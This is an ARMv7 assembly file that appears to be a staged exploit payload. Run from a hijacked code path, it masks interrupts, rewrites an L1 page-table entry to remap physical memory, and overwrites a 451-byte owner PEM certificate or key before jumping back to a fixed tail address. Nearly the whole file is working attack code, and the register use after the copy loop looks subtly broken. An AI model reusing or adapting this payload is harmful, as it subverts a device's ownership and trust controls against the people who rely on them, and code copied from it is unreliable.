/* T-433 swap phase-1 (ARM state). Design steps 1-6.
 * Counter guard + CPSR save/mask + pre-checks + record + one-bit STR
 * remap + maintenance + 451B write (single contiguous blob) + PoC
 * clean. Ends PoC-clean with the remap LIVE (phase-2 restores).
 * REQ+PEM blob (496B) at HDR_VA 0x40E4EAC8 (the whole OBJ0 middle):
 * [0]=magic, [4]=PA, [8]=expected L1, [12]=451, [20..471)=owner PEM.
 * NOTE: the status word (OUT+0x24 = 0xEB24) lies INSIDE the blob range;
 * the payload stores status only AFTER consuming the PEM bytes, and the
 * driver rewrites the whole blob before EVERY round's trigger (pre-arm
 * discipline, T-367), so the clobber is always post-read and re-written.
 * The driver MUST NOT skip the blob rewrite in any swap round.
 * OUT 0x40E4EB00: +0x24 status, +0x28 CPSR, +0x30 slot, +0x38 MVA.
 * Touches r0-r3 only (ir OUT, lr unused here).
 * No BL (proven-payload pattern). Tail 0x4005B8C4.
 */
    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_tail_nocpsr
    mrs r3, cpsr
    str r3, [ip, #0x28]
    mrs r2, cpsr
    orr r2, r2, #0xC0
    msr cpsr, r2
    ldr r0, =0x40E4EAC8
    ldr r1, [r0]
    ldr r2, =0x53573433
    cmp r1, r2
    bne refuse_e
    ldr r1, [r0, #4]
    ldr r3, [r0, #12]
    movw r2, #451
    cmp r3, r2
    bne refuse_e
    movw r2, #0xFFF
    and r3, r1, r2
    cmp r3, #0
    beq low12_ok
    movw r3, #0x33E
    cmp r3, r2
    bne refuse_e
low12_ok:
    lsr r2, r1, #20
    movw r3, #0x784
    cmp r2, r3
    blo refuse_e
    movw r3, #0x7FB
    cmp r2, r3
    bhi refuse_e
    lsl r3, r2, #20
    str r3, [ip, #0x38]
    lsl r2, r2, #2
    ldr r3, =0x3F004000
    add r3, r3, r2
    str r3, [ip, #0x30]
    movw r2, #0xFFF
    bic r3, r1, r2
    add r3, r3, #0x100000
    movw r2, #451
    add r2, r1, r2
    cmp r2, r3
    bhi refuse_e
    ldr r2, [ip, #0x30]
    ldr r2, [r2]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_e
    ldr r2, [ip, #0x38]
    ldr r1, =0x15406
    orr r2, r2, r1
    ldr r1, [ip, #0x30]
    str r2, [r1]
    ldr r2, [ip, #0x38]
    ldr r3, [ip, #0x30]
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c1, 0
    /* write 451B (single contiguous blob at REQ+20) */
    ldr r1, [r0, #4]
    adds r2, r0, #20
    movw r3, #451
write_loop:
    ldrb r0, [r2], #1
    strb r0, [r1], #1
    subs r3, r3, #1
    bne write_loop
    ldr r1, [r0, #4]
    movw r3, #0xFFF
    and r2, r1, r3
    cmp r2, #0
    beq clean_r40
    bic r1, r1, r3
    add r1, r1, #0x300
    mov r3, #9
    b clean_loop
clean_r40:
    mov r3, #8
clean_loop:
    mcr p15, 0, r1, c7, c14, 1
    add r1, r1, #64
    subs r3, r3, #1
    bne clean_loop
    mcr p15, 0, r1, c7, c10, 4
    mcr p15, 0, r1, c7, c1, 0
    mov r3, #1
    str r3, [ip, #0x24]
    b exit_tail
refuse_e: mov r3, #0xE1
    str r3, [ip, #0x24]
    b exit_tail
exit_tail:
    ldr r3, [ip, #0x28]
    msr cpsr, r3
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
exit_tail_nocpsr:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
